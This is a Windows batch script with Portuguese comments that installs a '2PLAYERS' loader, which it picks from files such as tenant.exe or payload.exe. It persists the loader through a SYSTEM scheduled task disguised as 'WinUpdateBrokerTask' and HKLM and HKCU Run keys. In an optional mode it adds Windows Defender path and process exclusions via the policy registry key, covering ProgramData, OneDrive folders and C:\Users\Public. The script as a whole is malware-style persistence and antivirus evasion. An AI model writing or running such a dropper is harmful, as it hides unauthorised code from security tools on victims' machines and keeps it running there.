@echo off
setlocal EnableExtensions EnableDelayedExpansion
rem 2PLAYERS installer - apenas cmd/reg/schtasks.
rem Uso: INSTALAR-2PLAYERS.cmd [caminho\tenant.exe] [-sem-exclusao | -com-exclusao]
rem   -sem-exclusao (padrao): MODO A, nao adiciona nenhuma exclusao de Defender.
rem   -com-exclusao: MODO B, adiciona exclusoes pela chave de POLITICA (registry).
rem Nao altera o SAC (VerifiedAndReputablePolicyState).

set "DEST=%ProgramData%\2PLAYERS"
set "NAME=2p_loader.exe"
set "SOURCE="
set "MODE=A"
set "TASKHELPER=%~dp02p_taskname.exe"
set "TASKXML=%~dp0INSTALAR-2PLAYERS-task.xml"

echo %* | findstr /I /C:"-com-exclusao" >nul 2>&1
if not errorlevel 1 set "MODE=B"

if "%~1"=="" goto :fallback
if /I "%~1"=="-sem-exclusao" goto :fallback
if /I "%~1"=="-com-exclusao" goto :fallback
if /I "%~1"=="/manter-sac" goto :fallback
if exist "%~f1" set "SOURCE=%~f1"
:fallback
if not defined SOURCE if exist "%~dp0tenant.exe" set "SOURCE=%~dp0tenant.exe"
if not defined SOURCE if exist "%~dp0loader.exe" set "SOURCE=%~dp0loader.exe"
if not defined SOURCE if exist "%~dp02p_loader.exe" set "SOURCE=%~dp02p_loader.exe"
if not defined SOURCE if exist "%~dp0payload.exe" set "SOURCE=%~dp0payload.exe"
if not defined SOURCE goto :nosrc
if not exist "%SOURCE%" goto :nosrc
if not exist "%TASKXML%" goto :noxml

net session >nul 2>&1
if errorlevel 1 goto :noadmin

taskkill /F /IM "%NAME%" >nul 2>&1
if not exist "%DEST%" mkdir "%DEST%" >nul 2>&1
if not exist "%DEST%" goto :mkdirerr

if "%MODE%"=="B" (
  call :excl "%DEST%"
  call :excl "%LOCALAPPDATA%\Microsoft\OneDrive"
  call :excl "C:\Users\Public"
  call :excl "%SystemRoot%\system32\config\systemprofile\AppData\Local\Microsoft\OneDrive"
  reg add "HKLM\SOFTWARE\Policies\Microsoft\Windows Defender\Exclusions\Processes" /v "%NAME%" /t REG_SZ /d "0" /f >nul 2>&1
  echo Modo B: exclusoes adicionadas pela chave de politica.
) else (
  echo Modo A: instalador sem exclusoes de Defender.
)

copy /Y "%SOURCE%" "%DEST%\%NAME%" >nul
if errorlevel 1 goto :copyerr

set "TASK=WinUpdateBrokerTask"
if exist "%TASKHELPER%" (
  "%TASKHELPER%" > "%TEMP%\2p_taskname.tmp" 2>nul
  if exist "%TEMP%\2p_taskname.tmp" set /p TASK=<"%TEMP%\2p_taskname.tmp"
  del /F /Q "%TEMP%\2p_taskname.tmp" >nul 2>&1
) else (
  echo Aviso: helper 2p_taskname.exe ausente; usando nome alternativo de tarefa.
)

schtasks /create /tn "%TASK%" /xml "%TASKXML%" /f >nul
if errorlevel 1 goto :taskerr
schtasks /run /tn "%TASK%" >nul 2>&1

reg add "HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run" /v "2PlayersAgent" /t REG_SZ /d "\"%DEST%\%NAME%\"" /f >nul
if errorlevel 1 goto :regerr
reg add "HKCU\Software\Microsoft\Windows\CurrentVersion\Run" /v "2PlayersAgent" /t REG_SZ /d "\"%DEST%\%NAME%\"" /f >nul
if errorlevel 1 goto :regerr

echo 2PLAYERS instalado. Modo=%MODE%
echo Loader: %DEST%\%NAME%
echo Tarefa SYSTEM: %TASK%
echo SAC nao foi alterado por este instalador.

start "" "%DEST%\%NAME%"
ping -n 3 127.0.0.1 >nul 2>&1
endlocal
exit /b 0

:excl
reg add "HKLM\SOFTWARE\Policies\Microsoft\Windows Defender\Exclusions\Paths" /v "%~1" /t REG_SZ /d "0" /f >nul 2>&1
exit /b 0

:nosrc
echo Nao encontrei o tenant. Uso: INSTALAR-2PLAYERS.cmd caminho\tenant.exe [-sem-exclusao^|-com-exclusao]
endlocal
exit /b 1

:noxml
echo Falta INSTALAR-2PLAYERS-task.xml ao lado do instalador.
endlocal
exit /b 1

:noadmin
echo Execute como Administrador.
endlocal
exit /b 1

:mkdirerr
echo Nao consegui criar %DEST%.
endlocal
exit /b 1

:copyerr
echo Nao consegui copiar o loader para %DEST%.
endlocal
exit /b 1

:taskerr
echo Nao consegui criar a tarefa SYSTEM (schtasks /xml).
endlocal
exit /b 1

:regerr
echo Nao consegui criar as chaves Run.
endlocal
exit /b 1
